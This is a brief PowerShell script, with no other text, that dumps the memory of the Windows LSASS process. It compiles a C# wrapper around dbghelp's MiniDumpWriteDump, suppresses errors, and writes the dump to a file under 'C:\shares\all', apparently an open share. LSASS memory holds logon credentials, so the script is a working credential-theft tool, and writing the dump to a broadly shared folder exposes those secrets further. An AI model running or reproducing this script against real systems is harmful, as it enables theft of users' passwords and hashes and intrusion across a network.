$ErrorActionPreference = 'SilentlyContinue'
$p = Get-Process lsass
$path = 'C:\shares\all\lsass.dmp'
Remove-Item $path -ErrorAction SilentlyContinue
# Use task manager style: dbghelp MiniDumpWriteDump via Add-Type
$src = @'
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;
public class MD {
  [DllImport("dbghelp.dll", SetLastError=true)]
  public static extern bool MiniDumpWriteDump(IntPtr hProcess, uint ProcessId, IntPtr hFile, int DumpType, IntPtr ExceptionParam, IntPtr UserStreamParam, IntPtr CallbackParam);
}
'@
Add-Type -TypeDefinition $src -Language CSharp
$h = [System.IO.File]::Create($path)
$ok = [MD]::MiniDumpWriteDump($p.Handle, $p.Id, $h.SafeFileHandle.DangerousGetHandle(), 2, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
$h.Close()
if (Test-Path $path) { Write-Host ("DUMP_OK " + (Get-Item $path).Length) } else { Write-Host "DUMP_FAIL" }
